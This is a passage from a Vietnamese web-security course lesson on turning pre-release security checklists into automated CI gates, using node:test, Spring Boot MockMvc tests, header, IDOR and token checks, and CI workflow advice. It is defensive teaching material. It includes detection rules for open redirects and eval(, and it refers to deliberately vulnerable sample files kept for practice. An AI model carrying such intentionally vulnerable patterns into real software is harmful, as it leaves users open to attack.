<p>Hai lưu ý thực tế về <code>OPS-04</code> ở trên: thứ nhất, <code>Dockerfile</code> bản <code>hardened</code> trong Demo 3 là <strong>bản minh hoạ rút gọn một tầng</strong> — với dự án Next.js thật, bước <code>next build</code> cần có <code>devDependencies</code>, nên production dùng <strong>Dockerfile nhiều tầng (multi-stage)</strong>: stage builder cài đủ <code>devDependencies</code> rồi chạy <code>next build</code>, còn stage cuối mới chạy <code>--omit=dev</code> (hoặc chép đầu ra <code>.next/standalone</code>) dưới quyền <code>USER node</code>. Thứ hai, để ý lý do <code>OPS-04</code> kiểm dòng <code>USER</code> <strong>cuối cùng</strong> (<code>userLines.at(-1)</code>): một biểu thức chính quy đơn giản như <code>/^USER&#92;s+(?!root&#92;b)/m</code> chỉ kiểm xem có tồn tại một dòng <code>USER</code> khác <code>root</code> ở đâu đó hay không, nên vẫn báo <code>PASS</code> oan nếu Dockerfile ghi <code>USER node</code> ở giữa rồi lại đổi về <code>USER root</code> ở cuối tệp.</p>

<p>Bước nâng cấp cuối cùng: biến các mục kiểm từ "script nhớ thì chạy" thành <strong>cổng kiểm soát CI tự động</strong> (<em>CI security gate</em>). Node.js tích hợp sẵn bộ chạy test (<code>node:test</code>) và kiểm khẳng định chặt (<code>node:assert/strict</code>) — không cần cài thêm thư viện nào. Giải thích nhanh cú pháp: <code>test.before(...)</code> bật server thử một lần trước khi chạy bộ test, <code>test.after(...)</code> đảm bảo đóng server kể cả khi có ca thất bại, còn <code>assert.equal(actual, expected)</code> sẽ làm tiến trình thoát mã khác 0 (tự chặn nút Merge trên GitHub Actions) ngay khi bất kỳ nguyên tắc bảo mật nào bị phá vỡ.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/04-pre-release-gate.mjs</span>
<span class="tok-comment">// Biến các mục checklist thành cổng CI tự động bằng node:test có sẵn (0 gói cài thêm).</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18553;
const ORDERS = { '2001': { ownerId: 'u-101', note: 'An booking' }, '2002': { ownerId: 'u-102', note: 'Binh booking' } };
const TOKENS = new Map([['tok-an', { userId: 'u-101', version: 2 }]]);
const USER_VERSION = { 'u-101': 2 };

function startGateTarget() {
  const server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, 'http://127.0.0.1');
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');

    const auth = req.headers.authorization || '';
    const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
    const session = TOKENS.get(token);

    if (url.pathname.startsWith('/api/orders/')) {
      if (!session || session.version !== USER_VERSION[session.userId]) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED_OR_REVOKED' }));
      }
      const order = ORDERS[url.pathname.split('/').pop()];
      if (!order || order.ownerId !== session.userId) {
        res.writeHead(403, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'FORBIDDEN' }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(order));
    }

    if (url.pathname === '/api/internal-health') {
      const provided = Buffer.from(String(req.headers['x-internal-token'] || ''));
      const expected = Buffer.from('ci-secret-token-2026');
      const ok = provided.length === expected.length &amp;&amp; crypto.timingSafeEqual(provided, expected);
      res.writeHead(ok ? 200 : 401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok }));
    }

    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'NOT_FOUND' }));
  });
  return server;
}

const server = startGateTarget();
const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

test.before(async () =&gt; {
  await new Promise((resolve) =&gt; server.listen(PORT, '127.0.0.1', resolve));
});

test.after(() =&gt; {
  server.close();
});

test('GATE-01: Baseline security headers present and X-Powered-By absent', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2001&#96;);
  assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(res.headers.get('x-frame-options'), 'DENY');
  assert.equal(res.headers.get('x-powered-by'), null);
});

test('GATE-02: Unauthenticated request to order endpoint returns 401', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2001&#96;);
  assert.equal(res.status, 401);
});

test('GATE-03: IDOR check denies reading another user order with 403', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/orders/2002&#96;, {
    headers: { authorization: 'Bearer tok-an' },
  });
  assert.equal(res.status, 403);
});

test('GATE-04: Internal endpoint rejects wrong token and accepts timingSafeEqual match', async () =&gt; {
  const bad = await fetch(&#96;&#36;{base}/api/internal-health&#96;, {
    headers: { 'x-internal-token': 'wrong' },
  });
  assert.equal(bad.status, 401);
  const good = await fetch(&#96;&#36;{base}/api/internal-health&#96;, {
    headers: { 'x-internal-token': 'ci-secret-token-2026' },
  });
  assert.equal(good.status, 200);
});</code></pre>

<p>Chạy <code>node --test --test-reporter=spec chay/sec-10-1-checklist/04-pre-release-gate.mjs</code>:</p>
<div class="out">✔ GATE-01: Baseline security headers present and X-Powered-By absent (15.815708ms)
✔ GATE-02: Unauthenticated request to order endpoint returns 401 (1.491ms)
✔ GATE-03: IDOR check denies reading another user order with 403 (2.901ms)
✔ GATE-04: Internal endpoint rejects wrong token and accepts timingSafeEqual match (3.241167ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 108.00925</div>

<p>Không phải mục nào cũng cần chạy mỗi lần gõ phím. Hãy rải các lệnh kiểm theo bốn nhịp làm việc tự nhiên để bảo mật luôn nhanh và không gây phiền:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mỗi lần commit (trên máy cá nhân, dưới 3 giây)</div><div class="lz-nsub">Chạy quét bí mật (<code>gitleaks protect --staged</code>), kiểm <code>.gitignore</code> và <code>NEXT_PUBLIC_*</code> để khoá không bao giờ lọt vào lịch sử Git.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Mỗi Pull Request (GitHub Actions CI, 1–3 phút)</div><div class="lz-nsub">Chạy script quét tĩnh, bộ test cổng bảo mật <code>node:test</code> cho xác thực/IDOR/header (<a href="/courses/web-security/learn?lessonSlug=sec-3-4-test-quyen">Bài 3.4</a>), kiểm lockfile và <code>npm audit</code> (kèm Semgrep/CodeQL từ <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Trước mỗi đợt phát hành (staging sau nginx &amp; HTTPS)</div><div class="lz-nsub">Chạy lệnh <code>curl</code> trực tiếp kiểm HSTS/CSP/cookie <code>Secure</code>, từ chối CORS lạ, giới hạn body, container Docker không chạy <code>root</code> và log đã che bí mật.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Định kỳ hằng tuần / hằng tháng</div><div class="lz-nsub">Duyệt PR của Dependabot/Renovate, chạy thử khôi phục bản sao lưu vào CSDL tạm (<a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Bài 9.4</a>), thử kênh cảnh báo còn hoạt động và rà soát tay các route mới (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chạy checklist đúng một lần trước ngày bảo vệ rồi cất vào ngăn kéo.</strong> Độ an toàn của hệ thống bắt đầu tụt xuống ngay ở commit tiếp theo. Trong sự cố upload thật của dự án sinh viên đã nhắc ở mục 1, mã nguồn vốn đã có comment ghi tệp nguy hiểm bị chặn ở mọi đường tải lên — nhưng hai luồng URL ký sẵn thêm về sau lại vòng qua chốt kiểm đó. Hãy coi mỗi lỗi bảo mật bạn vừa vá là một ca test hoặc một luật grep vĩnh viễn trong CI để lớp lỗi ấy không bao giờ lặng lẽ quay lại.</p></div>

<h3>7. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm chưa đủ (trông có vẻ ổn nhưng vẫn hở)</th><th>Vì sao chưa đủ</th><th>Cách làm đúng</th></tr>
</thead>
<tbody>
<tr><td>Gắn <code>helmet()</code> mặc định trong Express rồi tick "Đã xong header"</td><td><code>helmet()</code> mặc định không biết tên miền CSP của app bạn, không sửa được lỗi <code>nginx</code> làm rớt header và không phủ các trang do Next.js trả về</td><td>Cấu hình rõ CSP + danh sách trắng CORS VÀ kiểm phản hồi cuối cùng sau <code>nginx</code>/HTTPS bằng <code>curl -sI</code></td></tr>
<tr><td>Kiểm <code>NEXT_PUBLIC_*</code> chỉ bằng cách đọc tệp <code>.env.example</code></td><td>Bí mật vẫn có thể bị dán trong <code>.env.production</code>, mục <code>env:</code> của <code>next.config</code>, hoặc bị import gián tiếp vào Client Component</td><td>Quét cả tệp nguồn/env LẪN các gói JS đã build trong <code>.next/static/</code> trước khi deploy</td></tr>
<tr><td>Chạy <code>npm audit</code> một lần rồi bỏ qua cảnh báo mức cao</td><td>Kết quả chạy tay nhanh chóng cũ sau vài ngày; còn bấm bừa <code>npm audit fix --force</code> dễ làm vỡ bản chạy thật</td><td>Commit <code>package-lock.json</code>, dùng <code>npm ci --ignore-scripts</code> trong CI/Docker, phân loại cảnh báo (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>) và bật Dependabot/Renovate</td></tr>
<tr><td>Chỉ đặt chốt kiểm đăng nhập ở <code>middleware.ts</code> của Next.js</td><td>Không kiểm được quyền sở hữu từng bản ghi (IDOR) và tạo điểm gãy duy nhất (<code>CVE-2025-29927</code>)</td><td>Kiểm phiên + vai trò + quyền sở hữu ngay trong từng Server Action, Route Handler và controller Express</td></tr>
<tr><td>Chỉ thử "chưa đăng nhập &rarr; 401"</td><td>Vẫn xanh dù người dùng A đọc được dữ liệu người dùng B, nâng quyền thành <code>admin</code> hay dùng lại token cũ sau khi đổi mật khẩu</td><td>Chạy bộ test ma trận vai trò &times; endpoint (401 ẩn danh, 403 người khác, 401 token đã thu hồi, 200 đúng chủ)</td></tr>
<tr><td>Giữ một bảng checklist tĩnh trên Notion để người mở PR tự tick</td><td>Gặp hạn gấp ai cũng tick theo trí nhớ mà không chạy kiểm thật</td><td>Bắt buộc cổng CI tự động (<code>npm run security:check</code> + <code>node:test</code>) và rút gọn checklist người đọc xuống vài câu hỏi logic nghiệp vụ</td></tr>
</tbody>
</table>

<h3>8. Bên Spring Boot / Java thì sao? — và các biến thể nâng cao</h3>
<p>Nếu dự án thực tập OJT hoặc môn học của bạn dùng <strong>Spring Boot 3 + Spring Security 6</strong> (<a href="/courses/spring-boot">khoá Spring Boot</a>), nguyên tắc "mỗi mục checklist có một lệnh kiểm" áp dụng y hệt. Spring Security đã bật sẵn nhiều mặc định tốt (chống CSRF cho phiên trình duyệt, header <code>X-Content-Type-Options: nosniff</code> và <code>X-Frame-Options: DENY</code>, bộ băm BCrypt/Argon2), nhưng các đội vẫn hay cấu hình <code>permitAll()</code> quá tay, mở công khai <code>/actuator/env</code> hoặc quên kiểm chủ sở hữu ở tầng service.</p>
<p>Giải thích nhanh annotation (chú thích siêu dữ liệu) trong Java trước khi đọc mã: <code>@SpringBootTest</code> khởi chạy ngữ cảnh ứng dụng thật để test tích hợp; <code>@AutoConfigureMockMvc</code> tiêm đối tượng <code>MockMvc</code> giúp gửi request HTTP mô phỏng mà không cần mở cổng mạng; còn <code>@WithMockUser(username = "u-101", roles = "STUDENT")</code> giả lập đúng một tài khoản đã đăng nhập cho từng ca test để khẳng định truy cập vào đơn của người khác phải trả <code>403 Forbidden</code>.</p>
<p><em>(Đoạn mã Java/YAML dưới đây để minh hoạ ngữ cảnh Spring Boot, không chạy trong môi trường Node.js của bài; cùng hành vi với Demo 2 và Demo 4 ở trên.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// src/test/java/com/labflow/security/PreReleaseSecurityChecklistTest.java</span>
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.web.servlet.MockMvc;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
class PreReleaseSecurityChecklistTest {

  @Autowired
  private MockMvc mockMvc;

  <span class="tok-comment">// Giả định SecurityFilterChain của API cấu hình AuthenticationEntryPoint (vd. httpBasic / HttpStatusEntryPoint(401));</span>
  <span class="tok-comment">// nếu dùng formLogin() mặc định cho trình duyệt, Spring Security sẽ redirect 302 thay vì trả 401.</span>
  @Test
  void unauthenticatedOrderRequestReturns401AndBaselineHeaders() throws Exception {
    mockMvc.perform(get("/api/orders/1001"))
        .andExpect(status().isUnauthorized())
        .andExpect(header().string("X-Content-Type-Options", "nosniff"))
        .andExpect(header().string("X-Frame-Options", "DENY"));
  }

  @Test
  @WithMockUser(username = "u-101", roles = "STUDENT")
  void studentCannotReadAnotherUsersOrderOrActuatorEnv() throws Exception {
    mockMvc.perform(get("/api/orders/1002"))
        .andExpect(status().isForbidden());
    <span class="tok-comment">// Trả 404 khi management.endpoints.web.exposure.include=health (env không được expose);</span>
    <span class="tok-comment">// nếu có expose cho vận hành nội bộ, chặn bằng quyền ADMIN và kỳ vọng isForbidden() (403).</span>
    mockMvc.perform(get("/actuator/env"))
        .andExpect(status().isNotFound());
  }
}</code></pre>
<p>Lưu ý hai chi tiết của Spring Security trong test trên: <code>isUnauthorized()</code> (<code>401</code>) chỉ đúng khi chuỗi bảo mật API đã cấu hình <code>AuthenticationEntryPoint</code> (như <code>httpBasic</code>, <code>oauth2ResourceServer</code> hoặc <code>HttpStatusEntryPoint</code>) thay vì <code>formLogin()</code> mặc định (chuyển hướng <code>302</code>); còn <code>/actuator/env</code> trả <code>404</code> khi không được expose trên production (nếu hệ thống có expose cho vận hành nội bộ, hãy khoá bằng quyền quản trị và đổi kỳ vọng thành <code>403</code>). Đi kèm lớp test trên, checklist cho tệp <code>application-prod.yml</code> của Spring Boot kiểm rõ bốn mục (kiểm được bằng <code>git grep</code>): <code>spring.web.error.include-stacktrace: never</code>, <code>spring.web.error.include-message: never</code> (ở Boot 3 cả hai bắt đầu bằng <code>server.error.</code>, còn Boot 4 bỏ qua tên cũ đó), <code>management.endpoints.web.exposure.include: health</code> (không bao giờ để <code>*</code> trên production), và chạy kiểm tra thư viện phụ thuộc bằng plugin Maven/Gradle trong CI.</p>

<p><strong>Ba biến thể nâng cao mà kỹ sư lâu năm và phỏng vấn viên hay nhắc tới:</strong></p>
<ol>
<li><strong>OWASP ASVS (Application Security Verification Standard — Chuẩn kiểm chứng bảo mật ứng dụng):</strong> Nếu OWASP Top 10:2025 là danh sách nhận thức 10 nhóm rủi ro lớn nhất, thì <strong>OWASP ASVS</strong> là bộ checklist kiểm chứng chính thức cực chi tiết chia làm ba cấp độ: <strong>Level 1</strong> (mức cơ bản mọi web nên đạt — phần lớn tự động hoá và kiểm từ ngoài vào được), <strong>Level 2</strong> (mức chuẩn cho ứng dụng lưu dữ liệu nhạy cảm, đòi hỏi review mã và mô hình hoá mối đe doạ), và <strong>Level 3</strong> (hệ thống trọng yếu như ngân hàng, y tế).</li>
<li><strong>Quét thành phẩm sau build, không chỉ quét mã nguồn:</strong> Lệnh grep trên mã nguồn có thể bỏ lọt bí mật được chèn lúc build qua biến môi trường hoặc kéo vào từ một thư viện con. Đội vận hành thật còn quét thẳng đầu ra đã biên dịch: grep thư mục <code>.next/static/chunks/</code> để tìm tiền tố khoá API và chạy <code>docker history --no-trunc</code> hoặc soi các tầng ảnh để chứng minh tệp <code>.env</code> không lọt vào container cuối.</li>
<li><strong>Giới hạn của checklist dùng regex (và lý do cần Bài 10.2 &amp; 10.3):</strong> Các luật regex chạy rất nhanh và không cần cài gói, nhưng không lần được luồng dữ liệu đi qua nhiều tệp (ví dụ dữ liệu bẩn truyền qua ba hàm phụ rồi mới chạm vào câu SQL) và không phát hiện lỗi logic nghiệp vụ (ví dụ áp mã giảm giá hai lần hay gộp tài khoản OAuth chưa xác thực). Vì vậy checklist chỉ là bước 1 của Chương 10 — đi tiếp sau nó là công cụ quét AST/DAST (ZAP, Semgrep, CodeQL ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) và rà soát mã nguồn theo luồng dữ liệu bằng mắt (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</li>
</ol>

<h3>Ở công ty làm thế nào</h3>
<p>Ở các đội kỹ thuật bài bản — kể cả công ty gia công phần mềm lớn hay công ty sản phẩm bạn sắp vào thực tập OJT — checklist bảo mật được chia rạch ròi giữa <strong>máy</strong> và <strong>người</strong>:</p>
<ul>
<li><strong>Máy lo toàn bộ mục lặp lại được (cổng CI bắt buộc):</strong> Mọi Pull Request đều tự động chạy quét bí mật, kiểm tra phụ thuộc, luật lint/SAST và bộ test tích hợp kiểm xác thực, IDOR, header, cờ cookie (<a href="/courses/devsecops">khoá DevSecOps</a>, <a href="/courses/github-actions">khoá GitHub Actions</a>). Chỉ cần một cổng đỏ, nút Merge bị khoá.</li>
<li><strong>Người lo một checklist PR ngắn gọn (5–8 ý):</strong> Thay vì bảng 90 dòng không ai đọc, mẫu mô tả PR chỉ hỏi những thứ máy khó tự hiểu: <em>"PR này có thêm endpoint hay Server Action mới không? Nếu có, test kiểm quyền sở hữu nằm ở tệp nào? Có thêm luồng upload hay gọi URL ngoài không? Có sửa vai trò, cookie hay cấu hình nginx không?"</em></li>
<li><strong>Kiểm chứng staging trước phát hành:</strong> Trước khi gắn tag đẩy lên production, một script kiểm khói (smoke check) chạy thẳng vào môi trường staging đứng sau proxy/CDN thật để chốt lại TLS, HSTS, CSP, CORS và kênh cảnh báo.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"Trước khi deploy một tính năng mới của ứng dụng Node.js + Next.js lên production, bạn kiểm tra bảo mật những gì?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Chia câu trả lời theo bốn nhóm mạch lạc thay vì liệt kê rời rạc: (1) <em>mã nguồn &amp; bí mật</em> (không nối SQL/shell, HTML đã làm sạch, không lộ bí mật trong Git hay <code>NEXT_PUBLIC_*</code>, so token bằng <code>timingSafeEqual</code>), (2) <em>xác thực &amp; phân quyền</em> (mọi API và Server Action mới đều kiểm phiên + chủ sở hữu + danh sách trường được phép cập nhật, có test tự động cho <code>401</code>/<code>403</code>), (3) <em>tầng chạy thật &amp; trình duyệt</em> (kiểm header, cờ cookie, CORS allow-list, giới hạn body và phản hồi lỗi 500 an toàn ngay sau <code>nginx</code>/HTTPS), và (4) <em>chuỗi cung ứng &amp; vận hành</em> (lockfile + phân loại <code>npm audit</code>, container Docker không chạy <code>root</code>, log không lộ bí mật).</li>
<li><strong>"Vì sao kiểm tra đăng nhập trong <code>middleware.ts</code> của Next.js là chưa đủ?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Hai lý do: thứ nhất, middleware đứng ở vòng ngoài nên thường không biết chi tiết quyền sở hữu từng bản ghi (IDOR/BOLA); thứ hai, đặt bảo mật ở một lớp duy nhất vi phạm nguyên tắc phòng thủ nhiều lớp — như lỗ hổng <code>CVE-2025-29927</code> (tháng 3/2025) cho thấy, nếu middleware bị vượt qua hoặc khớp sai đường dẫn thì mọi Server Action và Route Handler phía sau sẽ bị lộ trừ khi chính mỗi handler tự kiểm lại phiên và quyền.</li>
<li><strong>"Đội bạn có bảng checklist bảo mật trên Notion nhưng vẫn để lọt lỗi IDOR và lộ khoá API lên production. Bạn sẽ sửa quy trình thế nào?"</strong><br>
<em>Gợi ý trả lời gọn:</em> Chuyển mọi mục tự động hoá được ra khỏi Notion vào CI: gắn quét bí mật ở pre-commit và CI (kèm kiểm <code>NEXT_PUBLIC_*</code> và bundle sau build), yêu cầu test ma trận vai trò &times; endpoint cho mọi route mới, rồi thu gọn checklist con người xuống vài câu hỏi logic nghiệp vụ. Mỗi sự cố thật sau khi vá đều được viết thành test hồi quy vĩnh viễn để không tái phát. (Bạn sẽ luyện sâu thêm các câu hỏi phỏng vấn bảo mật ở <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Bài 10.4</a>.)</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả bốn script demo ngay trên máy bạn: <code>node chay/sec-10-1-checklist/01-static-code-checklist.mjs</code>, <code>node chay/sec-10-1-checklist/02-live-http-checklist.mjs</code>, <code>node chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</code> và <code>node --test --test-reporter=spec chay/sec-10-1-checklist/04-pre-release-gate.mjs</code>. Xác nhận tất cả bản đã cứng hoá đều đạt 100%.</li>
<li>Tạo một bản sao cục bộ của tệp <code>chay/sec-10-1-checklist/01-static-code-checklist.mjs</code> và thêm luật mới <code>CHK-08</code> để bắt lỗi chuyển hướng mở (ví dụ <code>res.redirect(req.query</code>) hoặc thực thi mã động (<code>eval(</code>). Thêm một tệp có lỗ vào <code>vulnDir</code> và bản đã sửa vào <code>safeDir</code>, chạy lại để thấy <code>CHK-08</code> báo <code>FAIL</code> trên bản có lỗ và <code>PASS</code> trên bản đã vá.</li>
<li>Tạo một bản sao cục bộ của tệp <code>chay/sec-10-1-checklist/04-pre-release-gate.mjs</code> và bổ sung ca kiểm <code>GATE-05</code>: tăng <code>USER_VERSION['u-101']</code> lên để mô phỏng việc vừa đổi mật khẩu, rồi khẳng định gửi lại <code>Bearer tok-an</code> tới <code>/api/orders/2001</code> phải nhận mã HTTP <code>401</code> với lỗi <code>UNAUTHENTICATED_OR_REVOKED</code>.</li>
<li>Chạy thử các lệnh <code>git grep</code> và <code>npm audit --omit=dev --audit-level=high</code> ở Mục 3 trên chính một dự án Node/Next.js của bạn (đồ án SWP391 hoặc web cá nhân) và ghi lại ít nhất hai phát hiện hoặc mục đã kiểm đạt.</li>
</ol>
<p><strong>Đạt khi:</strong> Bản sao script quét tĩnh của bạn in <code>Summary: 0/8 checks passed.</code> ở cây có lỗ và <code>Summary: 8/8 checks passed.</code> ở cây đã vá, bộ test <code>node:test</code> của bạn chạy xanh <code>5/5</code> ca gồm cả <code>GATE-05</code>, và bạn đã chạy thực tế ít nhất ba lệnh checklist trên chính repo của mình.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Executable checklist (checklist thực thi được)</span><span class="v">Danh sách kiểm bảo mật trong đó mỗi mục đều gắn với một lệnh hoặc bài test chạy thật cho ra bằng chứng PASS/FAIL thay vì tick bằng trí nhớ.</span></div>
<div class="kv"><span class="k">Security gate (cổng kiểm soát bảo mật)</span><span class="v">Bước kiểm tự động trong CI/CD (như <code>node:test</code>, quét bí mật, <code>npm audit</code>) tự khoá việc gộp mã hoặc phát hành khi có mục bảo mật trượt.</span></div>
<div class="kv"><span class="k">OWASP ASVS (Chuẩn kiểm chứng bảo mật ứng dụng)</span><span class="v">Bộ tiêu chuẩn checklist chi tiết của OWASP chia theo 3 cấp độ đảm bảo (Level 1, 2, 3) để kiểm chứng mức an toàn của ứng dụng web.</span></div>
<div class="kv"><span class="k">Defence in depth (phòng thủ nhiều lớp)</span><span class="v">Xếp nhiều chốt bảo vệ độc lập (ví dụ middleware Next.js + kiểm phiên trong handler + kiểm chủ sở hữu ở truy vấn CSDL) để một chốt hỏng không làm sập cả hệ thống.</span></div>
<div class="kv"><span class="k">Timing-safe comparison (so sánh hằng thời gian)</span><span class="v">So sánh bí mật/HMAC trong thời gian không đổi (<code>crypto.timingSafeEqual</code>) để kẻ xấu không đoán dần từng ký tự qua chênh lệch thời gian phản hồi.</span></div>
<div class="kv"><span class="k">Regression test (kiểm thử hồi quy)</span><span class="v">Bài test tự động viết ngay sau khi vá một lỗ hổng nhằm đảm bảo đúng lỗi đó không bao giờ lén quay lại ở các lần sửa sau.</span></div>
<div class="kv"><span class="k">Pre-release verification (kiểm chứng trước phát hành)</span><span class="v">Các lệnh kiểm chạy trực tiếp lên môi trường staging (đứng sau HTTPS và <code>nginx</code> thật) ngay trước khi đẩy bản mới ra người dùng.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Checklist bảo mật đọc bằng trí nhớ chỉ là hình thức; mọi mục bắt buộc phải gắn với một lệnh kiểm chạy được kèm dấu hiệu <code>PASS</code>/<code>FAIL</code> rõ ràng.</li>
<li>Phải phủ đủ cả 6 tầng của ứng dụng Node + Next.js: dữ liệu vào/XSS, xác thực &amp; phân quyền, trình duyệt/header/Next.js, phía server/xử lý lỗi, bí mật/thư viện/Docker và log/sao lưu.</li>
<li>Kết hợp quét tĩnh mã nguồn (nhanh, bắt lỗi cấu hình và bí mật) với kiểm trực tiếp HTTP lúc chạy (bắt IDOR, gán hàng loạt, cờ cookie, CORS, giới hạn body và thu hồi phiên).</li>
<li>Không bao giờ coi <code>middleware.ts</code> của Next.js là hàng rào phân quyền duy nhất (<code>CVE-2025-29927</code>); luôn tự kiểm phiên và chủ sở hữu bên trong từng Route Handler và Server Action.</li>
<li>Luôn kiểm header bảo mật và cookie <code>Secure</code> qua lớp <code>nginx</code> + HTTPS thật thay vì chỉ kiểm trên <code>localhost</code>.</li>
<li>Đưa các mục kiểm lặp lại được thành cổng CI <code>node:test</code> để mọi Pull Request tương lai đều được kiểm tự động trước khi gộp mã.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 10.2 — Công cụ quét: ZAP, Semgrep, CodeQL</span><span class="lc-sub">Vượt qua giới hạn của checklist regex bằng phân tích tĩnh theo AST (Semgrep, CodeQL), quét động (OWASP ZAP) và cách lọc dương tính giả.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: DevSecOps — Security in CI/CD</span><span class="lc-sub">Tích hợp cổng kiểm soát bảo mật, quét bí mật, quét container và chính sách tự động trực tiếp vào đường ống triển khai.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Next.js — The React Framework</span><span class="lc-sub">Ôn lại App Router, Server Actions, Middleware và các cấu hình production bạn vừa cứng hoá trong checklist này.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Tài liệu chuẩn chính thức</span><span class="lc-sub">Tra cứu 10 nhóm rủi ro mới nhất (gồm A03:2025 Lỗi chuỗi cung ứng và A10:2025 Xử lý ngoại lệ kém) được ánh xạ xuyên suốt checklist.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Hướng dẫn cứng hoá chính thức từ OWASP cho ứng dụng Node.js: header, giới hạn payload, xử lý lỗi và các API an toàn.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Express — Production Best Practices: Security</span><span class="lc-sub">Checklist bảo mật chính thức của Express về TLS, Helmet, cookie, rate limiting, tắt X-Powered-By và rà soát phụ thuộc.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Node.js — Bộ chạy test tích hợp (node:test)</span><span class="lc-sub">Tài liệu chính thức giúp biến các mục checklist bảo mật thành cổng kiểm soát CI không cần cài thêm thư viện ngoài.</span></span>
</a>
</div>
`,
    },
    {
      title: "10.2 — Scanners: ZAP, Semgrep, CodeQL|||10.2 — Công cụ quét: ZAP, Semgrep, CodeQL",
      slug: "sec-10-2-cong-cu",
      type: "LESSON",
      isFreePreview: true,
      description: "Cách chạy công cụ quét tự động OWASP ZAP (DAST), Semgrep (SAST theo mẫu AST) và CodeQL (SAST theo luồng dữ liệu) trên ứng dụng thử cục bộ, đọc báo cáo SARIF và lọc dương tính giả đúng quy trình.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Lesson 10.2 · Security review for your project</span>
<h2>Automated scanners catch what eyes miss — if you know how to run them, read them, and filter false positives</h2>
